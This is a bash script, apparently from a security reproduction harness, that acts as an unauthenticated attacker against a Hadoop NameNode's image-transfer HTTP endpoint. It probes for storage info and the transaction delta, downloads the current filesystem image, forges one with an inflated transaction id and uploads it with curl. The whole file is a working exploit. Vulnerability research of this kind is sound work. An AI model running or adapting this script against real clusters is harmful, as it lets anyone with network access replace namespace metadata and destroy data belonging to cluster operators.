#!/bin/bash
# U34 stage 3-b N-net attacker. Runs on the ATTACKER host (pc91), started by run-net.sh on the NameNode host with
# `env -i PATH=/usr/bin:/bin`: curl + python3 only, no Hadoop client, no Hadoop config, no credentials, no user name.
# The P1/P2/GET/P3 requests are those of stage 2's run.sh step 3, unchanged.
#   atk.sh probe  <NN URL> <dir>  P1 storage-info probe, P2 txid probe, GET of the newest image, build payload T (mkimage.py)
#                                 -> writes <dir>/vals (SI G T PB PMD5 PSHA RS RB) and prints it
#   atk.sh upload <NN URL> <dir>  P3 PUT of <dir>/pay.img with <dir>/vals -> prints P3S
set -u
MODE=$1; U=$2; A=$3; HN=$(cd "$(dirname "$0")" && pwd)
mkdir -p "$A" && cd "$A" || exit 9
alog() { echo "$(date +%s%3N) $*" >> $A/attack.log; }
CT=(-H 'Content-Type: application/octet-stream' -H 'Content-Transfer-Encoding: binary')
alog "[$MODE] attacker host $(hostname -f) uid=$(id -un) env-vars: $(env | cut -d= -f1 | sort | tr '\n' ' ')"
if [ "$MODE" = probe ]; then
  alog "P1 PUT $U/imagetransfer?txid=1&storageInfo=-1:0:0:x&File-Length=1 (empty body)"
  curl -sS -D p1.hdr -o p1.body -X PUT "${CT[@]}" --data-binary '' "$U/imagetransfer?txid=1&storageInfo=-1:0:0:x&File-Length=1" 2>>attack.log
  alog "P1 status: $(head -1 p1.hdr | tr -d '\r')"
  SI=$(head -1 p1.hdr | tr -d '\r' | sed -n 's/.*This namenode has storage info \([^ ]*\) but the secondary expected.*/\1/p'); SISRC=phrase
  [ -z "$SI" ] && { SI=$(grep -o 'This namenode has storage info [^ ]*' p1.body | head -1 | awk '{print $NF}'); SISRC=body; }
  alog "SI=$SI (from $SISRC)"
  [ -z "$SI" ] && { echo "SI="; exit 4; }
  alog "P2 PUT $U/imagetransfer?txid=1&storageInfo=$SI&File-Length=1 (empty body)"
  curl -sS -D p2.hdr -o p2.body -X PUT "${CT[@]}" --data-binary '' "$U/imagetransfer?txid=1&storageInfo=$SI&File-Length=1" 2>>attack.log
  P2S=$(head -1 p2.hdr | tr -d '\r'); alog "P2 status: $P2S"
  DELTA=$( { echo "$P2S"; cat p2.body; } | grep -o 'txnid delta since previous checkpoint is -\?[0-9]*' | head -1 | awk '{print $NF}')
  GD=$((1 - DELTA)); T=$((GD + 1000000))
  alog "delta=$DELTA -> G=$GD T=$T"
  alog "GET $U/imagetransfer?getimage=1&txid=latest"
  curl -sS -D get.hdr -o real.img "$U/imagetransfer?getimage=1&txid=latest" 2>>attack.log
  RS=$(sha256sum real.img | cut -c1-64); RB=$(stat -c %s real.img)
  alog "GET status: $(head -1 get.hdr | tr -d '\r'); real.img $RB B sha256 $RS"
  python3 -I $HN/mkimage.py forged pay.img --txid $T --ns-from real.img >> attack.log 2>&1
  PB=$(stat -c %s pay.img); PMD5=$(md5sum pay.img | cut -c1-32); PSHA=$(sha256sum pay.img | cut -c1-64)
  alog "payload T: $PB B md5 $PMD5 sha256 $PSHA"
  printf "SI='%s'\nSISRC=%s\nG=%s\nT=%s\nPB=%s\nPMD5=%s\nPSHA=%s\nRS=%s\nRB=%s\nP1S='%s'\nP2S='%s'\n" "$SI" $SISRC $GD $T $PB $PMD5 $PSHA $RS $RB \
    "$(head -1 p1.hdr | tr -d '\r' | tr "'" ' ')" "$(echo "$P2S" | tr "'" ' ')" > vals
  cat vals
elif [ "$MODE" = upload ]; then
  source ./vals
  alog "P3 PUT $U/imagetransfer?txid=$T&storageInfo=$SI&File-Length=$PB&imageFile=IMAGE X-MD5-Digest: $PMD5 body pay.img"
  curl -sS -D p3.hdr -o p3.body -X PUT "${CT[@]}" -H "X-MD5-Digest: $PMD5" --data-binary @pay.img \
    "$U/imagetransfer?txid=$T&storageInfo=$SI&File-Length=$PB&imageFile=IMAGE" 2>>attack.log
  P3S=$(grep -E '^HTTP/' p3.hdr | tail -1 | tr -d '\r'); alog "P3 status: $P3S; body $(stat -c %s p3.body) B"
  echo "P3S=$P3S"
fi
